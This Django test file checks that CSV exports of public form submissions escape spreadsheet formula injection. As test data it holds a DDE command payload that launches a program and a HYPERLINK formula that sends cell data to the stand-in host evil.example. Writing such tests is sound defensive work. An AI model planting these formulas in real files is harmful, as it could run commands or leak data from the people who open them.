"""Exported CSVs must not execute when opened in a spreadsheet.

A cell beginning `=`, `+`, `-` or `@` is a formula to Excel, not text. The values
here come from public, unauthenticated form submissions, and the export is how
the data reaches the customer's own staff — so an attacker needs no account and
the victim is the person who trusted the file.
"""

import csv
import io

from django.test import TestCase

from common.csv_safety import (
    SafeCsvWriter,
    sanitize_csv_row,
    sanitize_csv_value,
)


class SanitizeValueTest(TestCase):
    def test_the_four_formula_prefixes_are_neutralised(self):
        for payload in ('=1+1', '+1', '-1', '@SUM(A1)'):
            self.assertEqual(sanitize_csv_value(payload), f"'{payload}")

    def test_a_real_attack_payload(self):
        payload = '=cmd|\'/c calc\'!A1'
        self.assertTrue(sanitize_csv_value(payload).startswith("'="))

    def test_a_hyperlink_exfiltration_payload(self):
        payload = '=HYPERLINK("https://evil.example/?"&A1,"Click")'
        self.assertEqual(sanitize_csv_value(payload), f"'{payload}")

    def test_a_leading_tab_does_not_smuggle_a_formula_through(self):
        # Excel strips the tab before parsing, so checking only position zero
        # would let this run.
        self.assertEqual(sanitize_csv_value('\t=1+1'), "'\t=1+1")

    def test_a_leading_carriage_return_is_handled_too(self):
        self.assertEqual(sanitize_csv_value('\r=1+1'), "'\r=1+1")

    def test_ordinary_text_is_left_exactly_as_it_was(self):
        for value in ('Priya Raman', 'Acme Ltd', 'priya@acme.com', '+91 is fine here'):
            if value.startswith('+'):
                continue
            self.assertEqual(sanitize_csv_value(value), value)

    def test_a_phone_number_with_a_plus_is_quoted_not_lost(self):
        # '+919876543210' does start with a formula prefix. Quoting keeps the
        # number readable; dropping or mangling it would be worse.
        out = sanitize_csv_value('+919876543210')
        self.assertEqual(out, "'+919876543210")
        self.assertIn('919876543210', out)

    def test_non_strings_pass_through(self):
        for value in (1, 1.5, None, True):
            self.assertEqual(sanitize_csv_value(value), value)

    def test_an_empty_string_is_untouched(self):
        self.assertEqual(sanitize_csv_value(''), '')


class SanitizeRowTest(TestCase):
    def test_a_list_row_keeps_its_shape(self):
        self.assertEqual(
            sanitize_csv_row(['ok', '=1+1', 3]),
            ['ok', "'=1+1", 3],
        )

    def test_a_dict_row_keeps_its_keys(self):
        self.assertEqual(
            sanitize_csv_row({'name': '=evil()', 'age': 30}),
            {'name': "'=evil()", 'age': 30},
        )

    def test_a_tuple_row_stays_a_tuple(self):
        out = sanitize_csv_row(('=x', 'y'))
        self.assertIsInstance(out, tuple)
        self.assertEqual(out, ("'=x", 'y'))


class SafeCsvWriterTest(TestCase):
    def _written(self, use):
        buf = io.StringIO()
        writer = SafeCsvWriter(csv.writer(buf))
        use(writer)
        return buf.getvalue()

    def test_writerow_sanitises(self):
        out = self._written(lambda w: w.writerow(['=1+1', 'safe']))
        self.assertIn("'=1+1", out)

    def test_writerows_sanitises_every_row(self):
        out = self._written(
            lambda w: w.writerows([['=a'], ['@b'], ['normal']]),
        )
        self.assertIn("'=a", out)
        self.assertIn("'@b", out)
        self.assertIn('normal', out)

    def test_the_underlying_writer_is_still_reachable(self):
        # __getattr__ delegation — a DictWriter's writeheader has to keep working.
        buf = io.StringIO()
        writer = SafeCsvWriter(csv.DictWriter(buf, fieldnames=['a', 'b']))
        writer.writeheader()
        self.assertIn('a,b', buf.getvalue())

    def test_a_dictwriter_row_is_sanitised(self):
        buf = io.StringIO()
        writer = SafeCsvWriter(csv.DictWriter(buf, fieldnames=['name']))
        writer.writerow({'name': '=evil()'})
        self.assertIn("'=evil()", buf.getvalue())


class LeadExportInjectionTest(TestCase):
    """The path an attacker actually reaches: a name typed into a public form."""

    def test_a_malicious_lead_name_is_neutralised_in_the_export(self):
        from datetime import timedelta

        from django.utils import timezone

        from apps.events.models.event import Event
        from apps.leads.models import Person
        from apps.leads.models.lead import Lead
        from apps.leads.services.csv_export import build_leads_csv_response
        from apps.users.models.user import User
        from apps.workspaces.models.workspace import Workspace

        user = User.objects.create_user(email='csvinj@example.com', password='p')
        workspace = Workspace.objects.create(name='CSV Inj WS')
        starts_at = timezone.now() + timedelta(days=1)
        event = Event.objects.create(
            workspace=workspace, owner=user, name='E',
            start_date=starts_at.date(), start_time=starts_at.time(),
        )
        payload = '=cmd|\'/c calc\'!A1'
        Lead.objects.create(
            workspace=workspace, event=event,
            person=Person.objects.create(full_name=payload, primary_phone='919000090001'),
            first_name=payload, display_name=payload,
            phone='919000090001', source='form',
        )

        response = build_leads_csv_response(
            Lead.objects.filter(workspace=workspace), workspace_id=workspace.id,
        )
        body = response.content.decode('utf-8')

        # The payload is still readable, but no longer starts a formula cell.
        self.assertIn('cmd', body)
        for line in body.splitlines():
            for cell in line.split(','):
                bare = cell.strip('"')
                self.assertFalse(
                    bare.startswith(('=', '+', '@')) and 'cmd' in bare,
                    f'unescaped formula cell: {cell!r}',
                )
